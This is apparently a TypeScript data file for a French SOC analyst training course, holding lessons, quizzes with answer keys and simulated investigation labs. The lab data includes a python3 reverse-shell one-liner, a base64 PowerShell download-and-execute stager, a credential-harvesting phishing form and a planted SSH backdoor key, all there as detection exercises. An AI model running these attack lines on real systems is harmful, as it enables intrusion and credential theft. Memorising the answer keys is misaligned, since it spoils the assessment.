import { SocModule } from '../types/soc';

export const SOC_CURRICULUM: SocModule[] = [
  {
    id: 'mod-01-reseau',
    number: 1,
    phase: 'Fondations (Niveau 0)',
    title: 'Fondations Réseau, TCP/IP & Diagnostic Linux',
    subtitle: 'Ports critiques, DNS, sockets actifs et lecture de trafic de base sur un poste Linux.',
    durationMinutes: 45,
    skills: ['TCP/IP & Ports', 'DNS / HTTP', 'ss & netstat', 'Triages réseau'],
    mentorIntro:
      'Bienvenue sur le plateau. Avant de toucher un SIEM, un analyste SOC doit savoir lire une connexion réseau, repérer un port suspect et distinguer une IP privée RFC 1918 d’un relais externe.',
    mentorPassDebrief:
      'Solide diagnostic réseau. Vous savez désormais identifier une connexion sortante anormale depuis un terminal Linux sans paniquer.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-01-ports',
        title: 'Ports critiques et flux entrants/sortants en SOC',
        summary:
          'Dans 80 % des alertes L1, le numéro de port et le sens du flux (entrant vs sortant) suffisent à écarter ou confirmer un risque immédiat.',
        keyPoints: [
          'Ports d’administration à ne jamais exposer sur Internet : SSH (22), RDP (3389), SMB (445), WinRM (5985/5986).',
          'Ports de résolution et d’annuaire : DNS (53 UDP/TCP), LDAP (389/636), Kerberos (88).',
          'Une connexion sortante depuis un serveur web vers un port exotique (4444, 8443, 9001) en état ESTABLISHED évoque un reverse shell ou un beacon C2.'
        ],
        referenceTable: {
          headers: ['Port', 'Protocole', 'Usage légitime', 'Alerte SOC typique'],
          rows: [
            ['22/TCP', 'SSH', 'Administration Linux', 'Brute-force externe ou rebond latéral'],
            ['53/UDP', 'DNS', 'Résolution de noms', 'Tunneling DNS / exfiltration par sous-domaines'],
            ['445/TCP', 'SMB', 'Partages fichiers Windows', 'Mouvement latéral PsExec / Ransomware'],
            ['3389/TCP', 'RDP', 'Bureau à distance Windows', 'Accès initial après vol d’identifiants']
          ]
        },
        mentorWarning:
          'Ne confondez jamais le port source éphémère (49152–65535) avec le port de destination du service.'
      },
      {
        id: 'sec-01-rfc1918',
        title: 'Adressage RFC 1918 et inspection des sockets sous Linux',
        summary:
          'La commande ss -tunap (successeur moderne de netstat) relie instantanément une socket réseau active au PID et au binaire responsable.',
        keyPoints: [
          'Plages privées RFC 1918 : 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16.',
          'Toute destination hors RFC 1918 depuis un serveur de base de données isolé doit déclencher une levée de doute.',
          'Corrélez toujours ss -tunap avec ps aux et /etc/hosts pour repérer un détournement local.'
        ],
        codeOrLogExample: {
          label: 'Sortie ss -tunap sur un serveur web compromis',
          content:
            'tcp ESTAB 0 0 10.10.20.14:51422 198.51.100.77:4444 users:(("python3",pid=2419,fd=3))'
        },
        mentorWarning:
          'Un binaire système légitime (curl, python3, bash) ouvrant une connexion vers une IP publique inconnue est un grand classique du Living-off-the-Land.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m01-1',
        prompt: 'Quelle adresse IP appartient à une plage publique routable sur Internet ?',
        options: ['10.24.18.9', '172.20.4.12', '198.51.100.77', '192.168.100.5'],
        correctIndex: 2,
        explanation:
          '10.0.0.0/8, 172.16.0.0/12 et 192.168.0.0/16 sont des plages privées RFC 1918. 198.51.100.77 est externe.'
      },
      {
        id: 'q-m01-2',
        prompt: 'Quel port TCP est massivement exploité par les ransomwares pour se propager en interne sur Windows ?',
        options: ['445 (SMB)', '53 (DNS)', '123 (NTP)', '161 (SNMP)'],
        correctIndex: 0,
        explanation:
          'Le port 445/TCP (SMB) sert aux partages réseau Windows et aux mouvements latéraux (PsExec, chiffrement de partages).'
      },
      {
        id: 'q-m01-3',
        prompt: 'Quelle commande Linux permet d’afficher les connexions TCP/UDP actives avec les processus associés ?',
        options: ['df -h', 'ss -tunap', 'chmod 600', 'uname -a'],
        correctIndex: 1,
        explanation:
          'ss -tunap affiche les sockets TCP (-t), UDP (-u), en format numérique (-n), toutes (-a) avec le processus propriétaire (-p).'
      },
      {
        id: 'q-m01-4',
        prompt: 'Un serveur applicatif 10.10.20.14:51800 parle à 198.51.100.77:4444. Quel est le port du service distant ?',
        options: ['51800', '4444', '20', '14'],
        correctIndex: 1,
        explanation:
          '51800 est le port source éphémère côté client ; 4444 est le port d’écoute du serveur distant (classique reverse shell).'
      }
    ],
    lab: {
      type: 'terminal',
      hostname: 'srv-web-01',
      username: 'soc-l1',
      scenarioBrief:
        'L’IDS remonte un trafic sortant inhabituel depuis srv-web-01. Utilisez le terminal Linux pour identifier la connexion active suspecte, le processus et sa persistance.',
      objectives: [
        'Lister les connexions réseau actives avec ss -tunap',
        'Inspecter les processus en cours avec ps aux',
        'Vérifier les tâches planifiées suspectes dans crontab -l',
        'Tuer le processus malveillant (kill -9 <PID>)'
      ],
      availableCommandsHint: ['ss -tunap', 'ps aux', 'crontab -l', 'cat /etc/hosts', 'kill -9 2419'],
      commands: {
        help: 'Commandes disponibles : ss -tunap, ps aux, crontab -l, cat /etc/hosts, kill -9 <pid>',
        'ss -tunap':
          'Netid State  Local Address:Port   Peer Address:Port     Process\ntcp   LISTEN 0.0.0.0:22           0.0.0.0:*             users:(("sshd",pid=812,fd=3))\ntcp   LISTEN 0.0.0.0:443          0.0.0.0:*             users:(("nginx",pid=1044,fd=6))\ntcp   ESTAB  10.10.20.14:51422    198.51.100.77:4444    users:(("python3",pid=2419,fd=3))',
        'ps aux':
          'USER       PID %CPU COMMAND\nroot       812  0.0 /usr/sbin/sshd -D\nwww-data  1044  0.3 nginx: worker process\nwww-data  2419  1.8 python3 -c import socket,os,pty;s=socket.socket();s.connect(("198.51.100.77",4444))',
        'crontab -l':
          '# m h dom mon dow command\n*/5 * * * * /usr/bin/python3 /tmp/.cache_sync.py >/dev/null 2>&1',
        'cat /etc/hosts': '127.0.0.1 localhost\n10.10.20.14 srv-web-01.bastion.local'
      },
      dynamicPatterns: [
        {
          match: 'kill -9 2419',
          output: '[OK] Processus PID 2419 (python3 reverse shell) terminé. Socket vers 198.51.100.77:4444 fermée.',
          actionId: 'kill-revshell'
        },
        {
          match: 'kill 2419',
          output: '[OK] Signal SIGTERM envoyé au PID 2419. Processus terminé.',
          actionId: 'kill-revshell'
        }
      ],
      requiredActionId: 'kill-revshell',
      requiredActionLabel: 'Terminer le processus reverse shell (PID 2419)',
      questions: [
        {
          id: 'l01-ip',
          label: 'Adresse IP distante contactée par le reverse shell',
          placeholder: 'ex: 203.0.113.10',
          acceptedAnswers: ['198.51.100.77'],
          hint: 'Consultez la colonne Peer Address dans ss -tunap.'
        },
        {
          id: 'l01-pid',
          label: 'PID du processus python3 malveillant',
          placeholder: 'ex: 1234',
          acceptedAnswers: ['2419'],
          hint: 'Visible dans ss -tunap et ps aux.'
        },
        {
          id: 'l01-persist',
          label: 'Chemin du script de persistance trouvé dans la crontab',
          placeholder: 'ex: /tmp/script.py',
          acceptedAnswers: ['/tmp/.cache_sync.py'],
          hint: 'Exécutez crontab -l.'
        }
      ]
    }
  },
  {
    id: 'mod-02-linux-logs',
    number: 2,
    phase: 'Fondations (Niveau 0)',
    title: 'Journaux Linux, Authentification SSH & Durcissement',
    subtitle: 'Analyser /var/log/auth.log, repérer un brute-force réussi et vérifier la persistance.',
    durationMinutes: 45,
    skills: ['auth.log', 'SSH Brute-Force', 'Permissions Linux', 'Persistance SSH'],
    mentorIntro:
      'Un échec SSH isolé n’est que du bruit Internet. Dix échecs suivis d’un "Accepted password" depuis une IP externe, c’est une compromission avérée. Apprenez à trier vite.',
    mentorPassDebrief:
      'Parfait. Vous savez extraire l’IP attaquante, le compte compromis et repérer une clé SSH ajoutée clandestinement.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-02-authlog',
        title: 'Lire /var/log/auth.log efficacement',
        summary:
          'Sous Debian/Ubuntu, toutes les authentifications SSH, sudo et créations de comptes sont tracées dans /var/log/auth.log (ou /var/log/secure sous RHEL).',
        keyPoints: [
          'Failed password : tentative infructueuse (bruit ou brute-force).',
          'Accepted password / Accepted publickey : session ouverte — toujours vérifier l’IP source et l’heure.',
          'Vérifier immédiatement ~/.ssh/authorized_keys et /etc/passwd après toute connexion suspecte.'
        ],
        codeOrLogExample: {
          label: 'Extrait /var/log/auth.log',
          content:
            'May 14 02:14:09 bastion-gw sshd[4412]: Failed password for admin from 91.240.118.22 port 55210 ssh2\nMay 14 02:14:15 bastion-gw sshd[4419]: Accepted password for svc_backup from 91.240.118.22 port 55298 ssh2'
        },
        mentorWarning:
          'Les comptes de service (svc_backup, deploy) ne doivent jamais accepter de connexion SSH interactive par mot de passe.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m02-1',
        prompt: 'Dans quel fichier Debian/Ubuntu retrouve-t-on les connexions SSH et commandes sudo ?',
        options: ['/var/log/auth.log', '/etc/shadow', '/var/www/access.conf', '/proc/cpuinfo'],
        correctIndex: 0,
        explanation: '/var/log/auth.log centralise les événements PAM, SSH et sudo sur Debian/Ubuntu.'
      },
      {
        id: 'q-m02-2',
        prompt: 'Quel fichier un attaquant modifie-t-il souvent pour revenir en SSH sans mot de passe ?',
        options: ['~/.ssh/authorized_keys', '/etc/hostname', '/var/log/syslog', '/etc/fstab'],
        correctIndex: 0,
        explanation:
          'L’ajout d’une clé publique dans ~/.ssh/authorized_keys offre une persistance discrète (MITRE T1098.004).'
      },
      {
        id: 'q-m02-3',
        prompt: 'Quelle directive dans /etc/ssh/sshd_config interdit la connexion directe du compte root ?',
        options: ['PermitRootLogin no', 'AllowUsers root', 'Port 22', 'UseDNS yes'],
        correctIndex: 0,
        explanation: 'PermitRootLogin no empêche les connexions directes en tant que root.'
      }
    ],
    lab: {
      type: 'terminal',
      hostname: 'gw-ssh-02',
      username: 'soc-l1',
      scenarioBrief:
        'Des tentatives de brute-force SSH ont visé la passerelle gw-ssh-02 à 02h14. Vérifiez si un compte a été compromis, quelle clé a été posée, puis verrouillez le compte.',
      objectives: [
        'Consulter /var/log/auth.log pour trouver l’IP et le compte compromis',
        'Vérifier la persistance dans /home/svc_backup/.ssh/authorized_keys',
        'Verrouiller le compte compromis avec sudo usermod -L svc_backup'
      ],
      availableCommandsHint: [
        'cat /var/log/auth.log',
        'cat /home/svc_backup/.ssh/authorized_keys',
        'last -n 5',
        'sudo usermod -L svc_backup'
      ],
      commands: {
        help: 'Commandes : cat /var/log/auth.log, cat /home/svc_backup/.ssh/authorized_keys, last -n 5, sudo usermod -L svc_backup',
        'cat /var/log/auth.log':
          'May 14 02:14:01 gw-ssh-02 sshd[4401]: Failed password for root from 91.240.118.22 port 55102 ssh2\nMay 14 02:14:04 gw-ssh-02 sshd[4405]: Failed password for admin from 91.240.118.22 port 55140 ssh2\nMay 14 02:14:15 gw-ssh-02 sshd[4419]: Accepted password for svc_backup from 91.240.118.22 port 55298 ssh2\nMay 14 02:15:02 gw-ssh-02 sudo: svc_backup : TTY=pts/1 ; COMMAND=/bin/cat /etc/shadow',
        'cat /home/svc_backup/.ssh/authorized_keys':
          'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockBackdoorKey001 attacker@redops',
        'last -n 5':
          'svc_backup pts/1 91.240.118.22 Tue May 14 02:14 - 02:18 (00:04)\nadmin      pts/0 10.10.1.5     Mon May 13 17:02 - 17:45 (00:43)'
      },
      dynamicPatterns: [
        {
          match: 'usermod -L svc_backup',
          output: '[OK] Compte svc_backup verrouillé (mot de passe désactivé). Pensez à purger authorized_keys.',
          actionId: 'lock-svc-backup'
        }
      ],
      requiredActionId: 'lock-svc-backup',
      requiredActionLabel: 'Verrouiller le compte svc_backup (sudo usermod -L svc_backup)',
      questions: [
        {
          id: 'l02-ip',
          label: 'IP source de l’attaquant',
          placeholder: 'ex: 1.2.3.4',
          acceptedAnswers: ['91.240.118.22'],
          hint: 'Repérez l’IP sur la ligne Accepted password.'
        },
        {
          id: 'l02-user',
          label: 'Nom du compte compromis',
          placeholder: 'ex: admin',
          acceptedAnswers: ['svc_backup'],
          hint: 'Visible dans auth.log et last -n 5.'
        }
      ]
    }
  },
  {
    id: 'mod-03-phishing',
    number: 3,
    phase: 'Analyste SOC L1',
    title: 'Analyse Phishing, En-têtes SMTP & Pièces Jointes',
    subtitle: 'SPF, DKIM, DMARC, typosquatting, défangage d’IOC et actions de remédiation SEG.',
    durationMinutes: 50,
    skills: ['SPF/DKIM/DMARC', 'Analyse SMTP', 'IOC Defanging', 'Confinement Messagerie'],
    mentorIntro:
      'Le phishing reste le vecteur d’accès initial numéro 1. En SOC L1, vous devez lire un en-tête SMTP brut sans jamais cliquer sur le lien ni ouvrir la pièce jointe sur votre poste.',
    mentorPassDebrief:
      'Analyse d’en-têtes rigoureuse et défangage propre. Vous avez bloqué l’envoi avant que la comptabilité ne valide un virement frauduleux.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-03-smtp',
        title: 'Authentification messagerie : SPF, DKIM et DMARC',
        summary:
          'Le champ "From:" visible dans Outlook est trivialement falsifiable. La vérité se trouve dans Return-Path, les en-têtes Received (lus de bas en haut) et les résultats Authentication-Results.',
        keyPoints: [
          'SPF vérifie que l’IP d’envoi est autorisée par le domaine du Return-Path.',
          'DKIM signe cryptographiquement le corps et les en-têtes du mail.',
          'DMARC impose l’alignement entre le domaine visible (From) et SPF/DKIM.',
          'Quishing (QR-code phishing) & phishing IA : un e-mail sans faute d’orthographe contenant un QR code embarqué contourne les filtres d’URL classiques et bascule la victime vers son smartphone non supervisé.',
          'Défanguez toujours vos IOC dans les tickets : hxxp:// et [.] pour éviter les clics accidentels.'
        ],
        mentorWarning:
          'Ne transférez jamais un mail de phishing brut par messagerie sans l’encapsuler et sans défanger ses URL/IP. Extrayez toujours la cible d’un QR code suspect dans un décodeur isolé, jamais avec votre téléphone.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m03-1',
        prompt: 'Pourquoi doit-on défanger une URL malveillante (ex: hxxps://evil[.]com) dans un ticket SOC ?',
        options: [
          'Pour éviter qu’un analyste ou un outil de ticketing ne rende le lien cliquable par erreur',
          'Pour chiffrer le lien en AES-256',
          'Pour accélérer la résolution DNS',
          'Parce que les SIEM refusent le mot http'
        ],
        correctIndex: 0,
        explanation:
          'Le défangage neutralise les hyperliens automatiques dans les tickets, mails et rapports d’incident.'
      },
      {
        id: 'q-m03-2',
        prompt: 'Dans quel ordre lit-on les en-têtes Received d’un e-mail pour remonter au serveur émetteur initial ?',
        options: ['De bas en haut', 'De haut en bas', 'Par ordre alphabétique', 'Uniquement le premier'],
        correctIndex: 0,
        explanation:
          'Chaque relais ajoute son en-tête Received en haut du fichier : l’émetteur d’origine se situe donc en bas.'
      },
      {
        id: 'q-m03-3',
        prompt: 'Que vérifie le mécanisme SPF ?',
        options: [
          'Si l’IP du serveur émetteur est autorisée par l’enregistrement DNS du domaine expéditeur',
          'Si la pièce jointe contient une macro VBA',
          'Si le destinataire utilise MFA',
          'Si le certificat TLS du navigateur est valide'
        ],
        correctIndex: 0,
        explanation: 'SPF compare l’IP émettrice à la politique DNS TXT publiée par le domaine du Return-Path.'
      },
      {
        id: 'q-m03-4',
        prompt: 'Pourquoi le « Quishing » (phishing via QR code dans un e-mail ou PDF) contourne-t-il souvent les défenses classiques ?',
        options: [
          'L’URL est encodée dans une image non inspectée par certains filtres et pousse la victime à ouvrir le lien depuis son smartphone personnel hors proxy/EDR',
          'Les QR codes désactivent automatiquement DMARC',
          'Il fonctionne uniquement sur les serveurs Linux',
          'Il chiffre le serveur Exchange'
        ],
        correctIndex: 0,
        explanation: 'Le quishing échappe à l’analyse textuelle des liens et déplace la victime sur un appareil mobile souvent dépourvu d’EDR d’entreprise.'
      }
    ],
    lab: {
      type: 'phishing',
      scenarioBrief:
        'La directrice financière signale un courriel urgent prétendant venir de la banque partenaire. Analysez les en-têtes SMTP, l’URL réelle et le rapport sandbox de la pièce jointe.',
      objectives: [
        'Inspecter SPF, DKIM, DMARC et l’IP d’origine dans les en-têtes bruts',
        'Comparer l’URL affichée et l’URL réelle du bouton',
        'Défanger le domaine malveillant et sélectionner les bonnes actions de remédiation'
      ],
      email: {
        subject: 'URGENT : Validation virement fournisseur #FR-88412 avant 17h',
        fromDisplay: 'Service Trésorerie BNP',
        fromAddress: 'tresorerie@bnp-entreprises.fr',
        toAddress: 'claire.moreau@bastion-corp.fr',
        date: '14 Mai 2026 14:22:08 +0200',
        replyTo: 'finance-verif@bnp-securite-online.xyz',
        returnPath: '<bounce@mail-relay-88.ru>',
        spf: 'FAIL',
        dkim: 'NONE',
        dmarc: 'FAIL',
        originIp: '185.196.8.44',
        rawHeaders:
          'Received: from mail-relay-88.ru (185.196.8.44) by mx01.bastion-corp.fr\nAuthentication-Results: spf=fail (sender IP is 185.196.8.44); dkim=none; dmarc=fail\nFrom: "Service Trésorerie BNP" <tresorerie@bnp-entreprises.fr>\nReply-To: finance-verif@bnp-securite-online.xyz\nReturn-Path: <bounce@mail-relay-88.ru>',
        bodyParagraphs: [
          'Bonjour Madame Moreau,',
          'Un virement prioritaire de 48 900 EUR est bloqué en attente de votre signature électronique avant la clôture de 17h00.',
          'Veuillez consulter le bordereau ci-joint et confirmer vos identifiants sur notre portail sécurisé.'
        ],
        ctaText: 'Valider le virement sécurisé',
        ctaDisplayedUrl: 'https://entreprises.bnpparibas.fr/validation',
        ctaActualUrl: 'http://bnp-securite-online.xyz/login/m365-auth.php',
        attachment: {
          filename: 'Bordereau_Virement_88412.pdf.html',
          size: '42 Ko',
          sha256: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
          vtDetections: '41 / 68 moteurs (Phishing.HTML.CredHarvester)',
          sandboxBehavior:
            'Formulaire clonant la mire Microsoft 365 ; exfiltre le mot de passe en POST vers http://bnp-securite-online.xyz/collect.php'
        }
      },
      questions: [
        {
          id: 'l03-ip',
          label: 'IP réelle du serveur émetteur',
          placeholder: 'ex: 185.196.8.44',
          acceptedAnswers: ['185.196.8.44'],
          hint: 'Visible dans Authentication-Results / Received.'
        },
        {
          id: 'l03-domain',
          label: 'Domaine malveillant défangé (utilisez [.])',
          placeholder: 'ex: evil[.]xyz',
          acceptedAnswers: ['bnp-securite-online[.]xyz'],
          hint: 'Remplacez le point du domaine réel par [.].'
        }
      ],
      requiredActions: [
        { id: 'act-purge', label: 'Purger le mail sur toutes les boîtes Microsoft 365 / Exchange', shouldSelect: true },
        { id: 'act-block', label: 'Bloquer 185.196.8.44 et bnp-securite-online.xyz sur le SEG et le proxy', shouldSelect: true },
        { id: 'act-check-click', label: 'Vérifier les logs proxy/Entra ID si Claire Moreau a cliqué', shouldSelect: true },
        { id: 'act-reply', label: 'Répondre à l’expéditeur pour lui demander s’il est légitime', shouldSelect: false }
      ]
    }
  },
  {
    id: 'mod-04-siem',
    number: 4,
    phase: 'Analyste SOC L1',
    title: 'Triage SIEM, Corrélation & Faux Positifs',
    subtitle: 'Corréler Event IDs Windows 4625/4624/4672 dans un SIEM et qualifier une alerte.',
    durationMinutes: 55,
    skills: ['SIEM Triage', 'Windows Event IDs', 'Password Spraying', 'Escalade L2'],
    mentorIntro:
      'Un SIEM génère des centaines d’alertes par semaine. Votre valeur ajoutée de L1 n’est pas de tout escalader, mais de corréler les événements avant de décider : Faux Positif, Bénin Positif ou Vrai Positif.',
    mentorPassDebrief:
      'Qualification irréprochable : vous avez distingué le password spraying réussi du bruit de fond et identifié le bon ID MITRE.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-04-win-events',
        title: 'Les Event IDs Windows indispensables en SOC L1',
        summary:
          'Mémorisez ce socle Windows Security : il revient dans presque toutes les investigations Active Directory et entretiens techniques.',
        keyPoints: [
          '4624 : Ouverture de session réussie (vérifier Logon Type 3 réseau, 10 RDP).',
          '4625 : Échec d’ouverture de session (Password Spraying si 1 IP cible N comptes différents).',
          '4672 : Attribution de privilèges spéciaux (administrateur).',
          '4720 : Création d’un nouveau compte utilisateur.'
        ],
        referenceTable: {
          headers: ['Event ID', 'Signification', 'Signal d’alerte'],
          rows: [
            ['4625', 'Échec logon', 'Rafale vers plusieurs comptes = Password Spraying'],
            ['4624', 'Succès logon', 'Juste après rafale 4625 depuis la même IP'],
            ['4672', 'Privilèges spéciaux', 'Compte standard ou service obtenant SeDebugPrivilege'],
            ['4720', 'Création compte', 'Création nocturne hors ticket ITSM']
          ]
        },
        mentorWarning:
          'Un Password Spraying teste 1 seul mot de passe sur 50 comptes pour éviter le verrouillage Active Directory.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m04-1',
        prompt: 'Quelle différence distingue le Password Spraying du Brute-Force classique ?',
        options: [
          'Il teste très peu de mots de passe courants sur un grand nombre de comptes pour éviter le lockout',
          'Il ne cible que le compte Administrateur',
          'Il ne génère aucun Event ID 4625',
          'Il exploite uniquement le protocole ICMP'
        ],
        correctIndex: 0,
        explanation:
          'Le Password Spraying (MITRE T1110.003) reste sous le seuil de verrouillage par compte en testant 1–2 mots de passe sur beaucoup d’utilisateurs.'
      },
      {
        id: 'q-m04-2',
        prompt: 'Quel couple d’Event IDs Windows indique un échec suivi d’une connexion réussie ?',
        options: ['4625 puis 4624', '4688 puis 4698', '1102 puis 4720', '7045 puis 4663'],
        correctIndex: 0,
        explanation: '4625 correspond à l’échec de connexion et 4624 au succès de connexion.'
      },
      {
        id: 'q-m04-3',
        prompt: 'À quoi correspond le Logon Type 10 sur Windows ?',
        options: ['RemoteInteractive (RDP)', 'Logon physique au clavier', 'Exécution de service', 'Déverrouillage d’écran'],
        correctIndex: 0,
        explanation: 'Logon Type 10 identifie une connexion Bureau à distance (RDP / Terminal Services).'
      }
    ],
    lab: {
      type: 'siem',
      consoleName: 'Bastion SIEM — Splunk / Sentinel',
      alertTitle: 'Multi-Account Authentication Failure followed by RDP Success',
      scenarioBrief:
        'Une alerte haute gravité vient de tomber sur le contrôleur de domaine DC-PAR-01. Filtrez les logs SIEM, identifiez la technique MITRE, le compte compromis et le verdict.',
      objectives: [
        'Isoler l’adresse IP responsable de la rafale d’échecs 4625',
        'Repérer le compte qui a finalement ouvert une session 4624 Type 10',
        'Sélectionner la technique MITRE ATT&CK et le verdict adaptés'
      ],
      logs: [
        {
          id: 's04-1',
          timestamp: '2026-05-14 03:11:02',
          severity: 'INFO',
          host: 'DC-PAR-01',
          eventId: '4624',
          user: 'svc_monitor',
          srcIp: '10.10.5.12',
          action: 'Logon Type 3',
          details: 'Supervision planifiée Nagios',
          raw: 'EventID=4624 LogonType=3 Account=svc_monitor SrcIP=10.10.5.12'
        },
        {
          id: 's04-2',
          timestamp: '2026-05-14 03:12:10',
          severity: 'MEDIUM',
          host: 'DC-PAR-01',
          eventId: '4625',
          user: 'a.dupont',
          srcIp: '45.134.26.91',
          action: 'Failed Logon',
          details: 'Bad password (0xC000006A)',
          raw: 'EventID=4625 LogonType=10 Account=a.dupont SrcIP=45.134.26.91 Status=0xC000006A',
          isMalicious: true
        },
        {
          id: 's04-3',
          timestamp: '2026-05-14 03:12:14',
          severity: 'MEDIUM',
          host: 'DC-PAR-01',
          eventId: '4625',
          user: 'm.bernard',
          srcIp: '45.134.26.91',
          action: 'Failed Logon',
          details: 'Bad password (0xC000006A)',
          raw: 'EventID=4625 LogonType=10 Account=m.bernard SrcIP=45.134.26.91 Status=0xC000006A',
          isMalicious: true
        },
        {
          id: 's04-4',
          timestamp: '2026-05-14 03:12:19',
          severity: 'HIGH',
          host: 'DC-PAR-01',
          eventId: '4624',
          user: 'j.laurent',
          srcIp: '45.134.26.91',
          action: 'RDP Logon Success (Type 10)',
          details: 'Authentification réussie après rafale multi-comptes',
          raw: 'EventID=4624 LogonType=10 Account=j.laurent SrcIP=45.134.26.91',
          isMalicious: true
        },
        {
          id: 's04-5',
          timestamp: '2026-05-14 03:12:25',
          severity: 'CRITICAL',
          host: 'DC-PAR-01',
          eventId: '4672',
          user: 'j.laurent',
          srcIp: '45.134.26.91',
          action: 'Special Privileges Assigned',
          details: 'SeDebugPrivilege attribué sur DC-PAR-01',
          raw: 'EventID=4672 Account=j.laurent Privileges=SeDebugPrivilege',
          isMalicious: true
        }
      ],
      mitreOptions: [
        { id: 'T1110.003', name: 'Password Spraying', tactic: 'Credential Access', isCorrect: true },
        { id: 'T1566.001', name: 'Spearphishing Attachment', tactic: 'Initial Access', isCorrect: false },
        { id: 'T1486', name: 'Data Encrypted for Impact', tactic: 'Impact', isCorrect: false }
      ],
      verdictOptions: [
        { id: 'tp-escalate', label: 'Vrai Positif Critique — Escalade L2 + blocage IP & reset compte', isCorrect: true },
        { id: 'fp-close', label: 'Faux Positif — Clôturer sans action', isCorrect: false }
      ],
      questions: [
        {
          id: 'l04-ip',
          label: 'Adresse IP source de l’attaque',
          placeholder: 'ex: 45.134.26.91',
          acceptedAnswers: ['45.134.26.91'],
          hint: 'Filtrez sur 4625 ou 4624.'
        },
        {
          id: 'l04-user',
          label: 'Compte compromis qui a obtenu SeDebugPrivilege',
          placeholder: 'ex: j.laurent',
          acceptedAnswers: ['j.laurent'],
          hint: 'Consultez les Event IDs 4624 et 4672.'
        }
      ]
    }
  },
  {
    id: 'mod-05-edr',
    number: 5,
    phase: 'Analyste SOC L1',
    title: 'Investigation EDR, Arbre de Processus & PowerShell',
    subtitle: 'Chaîne parent-enfant suspecte (WINWORD → PowerShell -enc), décodage Base64 et confinement poste.',
    durationMinutes: 55,
    skills: ['EDR Process Tree', 'PowerShell Base64', 'LOLBins', 'Confinement Endpoint'],
    mentorIntro:
      'Quand Microsoft Word lance cmd.exe ou powershell.exe avec un argument -EncodedCommand, il n’y a plus aucun doute à avoir : on décode, on extrait le C2 et on isole le poste immédiatement.',
    mentorPassDebrief:
      'Excellent réflexe EDR. Vous avez décodé le stager, identifié le serveur C2 et isolé la machine avant l’exécution du payload de phase 2.',
    passScorePercent: 75,
    sections: [
      {
        id: 'sec-05-tree',
        title: 'Repérer une chaîne parent-enfant anormale',
        summary:
          'L’EDR reconstruit l’arbre des processus (Sysmon Event ID 1 / Windows 4688). Certaines relations parent → enfant sont quasi-systématiquement malveillantes.',
        keyPoints: [
          'WINWORD.EXE / EXCEL.EXE → powershell.exe / cmd.exe / mshta.exe : exécution de macro ou exploit documentaire.',
          'Flags PowerShell suspects : -nop (NoProfile), -w hidden (WindowStyle Hidden), -enc / -EncodedCommand.',
          'L’isolation réseau EDR coupe les flux C2 tout en conservant le canal d’administration SOC.'
        ],
        mentorWarning:
          'N’éteignez pas brutalement un poste compromis avant isolation EDR : vous perdriez la mémoire RAM volatile.'
      }
    ],
    theoryQuiz: [
      {
        id: 'q-m05-1',
        prompt: 'Quel couple parent → enfant sur un poste comptable est immédiatement suspect ?',
        options: [
          'WINWORD.EXE → powershell.exe -enc ...',
          'explorer.exe → chrome.exe',
          'services.exe → svchost.exe',
          'wininit.exe → lsass.exe'
        ],
        correctIndex: 0,
        explanation: 'Un traitement de texte n’a aucune raison légitime d’invoquer PowerShell en Base64.'
      },
      {
        id: 'q-m05-2',
        prompt: 'Pourquoi isole-t-on un poste via l’EDR plutôt que de l’éteindre électriquement ?',
        options: [
          'Pour couper le C2 et la propagation tout en préservant la RAM et le canal d’investigation',
          'Parce que l’extinction supprime les disques SSD',
          'Pour accélérer Windows Update',
          'L’EDR ne permet pas l’isolation réseau'
        ],
        correctIndex: 0,
        explanation: 'L’isolation EDR stoppe les communications latérales/C2 sans détruire les preuves volatiles.'
      },
      {
        id: 'q-m05-3',
        prompt: 'Quel paramètre PowerShell masque la fenêtre console à l’utilisateur victime ?',
        options: ['-WindowStyle Hidden (ou -w hidden)', '-GetHelp', '-FormatTable', '-Verbose'],
        correctIndex: 0,
        explanation: '-w hidden exécute le script en arrière-plan sans fenêtre visible.'
      }
    ],
    lab: {
      type: 'edr',
      hostname: 'WKS-COMPTA-19',
      alertTitle: 'Suspicious Office Child Process + Encoded PowerShell',
      scenarioBrief:
        'L’EDR CrowdStrike/Defender remonte une exécution PowerShell encodée en Base64 lancée par Word sur WKS-COMPTA-19. Inspectez l’arbre des processus, décodez la charge et isolez le poste.',
      objectives: [
        'Identifier le processus parent et le processus enfant suspect',
        'Décoder la charge Base64 pour extraire l’URL/IP C2',
        'Déclencher l’isolation réseau EDR de WKS-COMPTA-19'
      ],
      processes: [
        {
          pid: 1204,
          ppid: 680,
          name: 'explorer.exe',
          user: 'BASTION\\s.martin',
          integrity: 'Medium',
          commandLine: 'C:\\Windows\\explorer.exe',
          sha256: '4a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d'
        },
        {
          pid: 4820,
          ppid: 1204,
          name: 'WINWORD.EXE',
          user: 'BASTION\\s.martin',
          integrity: 'Medium',
          commandLine: '"C:\\Program Files\\Microsoft Office\\WINWORD.EXE" Facture_Urgente.docm',
          sha256: '7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e'
        },
        {
          pid: 5192,
          ppid: 4820,
          name: 'powershell.exe',
          user: 'BASTION\\s.martin',
          integrity: 'Medium',
          commandLine:
            'powershell.exe -nop -w hidden -enc aWV4IChpd3IgaHR0cDovLzE4NS4yMjAuMTAxLjQyL2EucHMxKQ==',
          network: 'TCP 10.10.30.19:53104 -> 185.220.101.42:80',
          suspicious: true,
          sha256: '9f8e7d6c5b4a39281716151413121110'
        }
      ],
      encodedPayload: 'aWV4IChpd3IgaHR0cDovLzE4NS4yMjAuMTAxLjQyL2EucHMxKQ==',
      decodedPayload: 'iex (iwr http://185.220.101.42/a.ps1)',
      requireHostIsolation: true,
      questions: [
        {
          id: 'l05-parent',
          label: 'Nom du processus parent ayant lancé PowerShell',
          placeholder: 'ex: WINWORD.EXE',
          acceptedAnswers: ['WINWORD.EXE', 'winword.exe'],
          hint: 'Vérifiez le PPID 4820 dans l’arbre des processus.'
        },
        {
          id: 'l05-c2',
